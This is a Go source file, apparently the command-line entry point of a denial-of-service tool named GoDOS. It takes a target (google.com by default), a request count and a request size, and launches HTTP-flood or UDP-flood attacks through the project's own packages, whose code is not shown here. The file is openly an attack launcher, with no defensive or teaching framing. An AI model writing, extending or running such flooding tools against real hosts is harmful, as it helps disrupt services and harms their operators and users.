package main

import (
	"flag"
	"fmt"
	"os"

	"github.com/cowsaymoe/GoDOS/pkg/httpFlood"
	udpFlood "github.com/cowsaymoe/GoDOS/pkg/udp_flood"
)

func main() {
	attackmethod := flag.String("m", "HTTP", "Attack method")
	target := flag.String("t", "http://google.com/", "Target")
	httpmethod := flag.String("ht", "GET", "HTTP method")
	requests := flag.Int("r", 100, "Number of requests")
	reqsize := flag.Int("s", 10, "Request size")
	flag.Parse()

	fmt.Println("Running attack on", *target, "with", *requests, "requests")

	// check for attack type
	if *attackmethod == "HTTP" {
		httpFlood.HTTPflood(*target, *httpmethod, *requests, *reqsize)
	} else if os.Args[1] == "udp" {
		udpFlood.DOS(os.Args[2], 6)
	} else {
		print("Invalid attack type")
		os.Exit(1)
	}
}
